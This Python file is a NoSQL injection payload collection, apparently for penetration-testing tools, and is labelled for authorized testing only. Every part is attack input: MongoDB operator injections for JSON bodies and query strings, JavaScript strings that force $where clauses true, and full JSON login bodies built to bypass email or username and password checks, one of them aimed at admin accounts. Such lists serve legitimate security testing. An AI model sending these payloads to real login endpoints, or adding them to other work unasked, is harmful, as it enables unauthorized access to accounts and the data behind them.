"""
NoSQL Injection Payload Dataset
For authorized security testing only.
"""

# Operator injection for JSON body
OPERATOR_PAYLOADS = [
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": ".*"},
    {"$nin": [1]},
    {"$exists": True},
    {"$ne": 1},
    {"$gt": -1},
    {"$regex": "^a"},
    {"$not": ""},
    {"$where": "1==1"},
]

# Query string injection payloads
QUERY_STRING_PAYLOADS = [
    ("[$ne]", ""),
    ("[$gt]", ""),
    ("[$regex]", ".*"),
    ("[$exists]", "true"),
    ("[$nin][]", "1"),
    ("[$ne]", "1"),
]

# JavaScript injection for $where
JAVASCRIPT_INJECTION = [
    "';return true;var a='",
    "1;return true;var a=",
    "a]||1==1//",
    "';return(true);var a='",
    "0;return true",
]

# Full auth bypass JSON bodies
AUTH_BYPASS = [
    {"email": {"$ne": ""}, "password": {"$ne": ""}},
    {"email": {"$gt": ""}, "password": {"$gt": ""}},
    {"email": {"$regex": "admin"}, "password": {"$ne": ""}},
    {"email": {"$regex": ".*"}, "password": {"$regex": ".*"}},
    {"email": {"$nin": []}, "password": {"$nin": []}},
    {"username": {"$ne": ""}, "password": {"$ne": ""}},
    {"username": {"$gt": ""}, "password": {"$gt": ""}},
    {"user": {"$ne": ""}, "password": {"$ne": ""}},
]
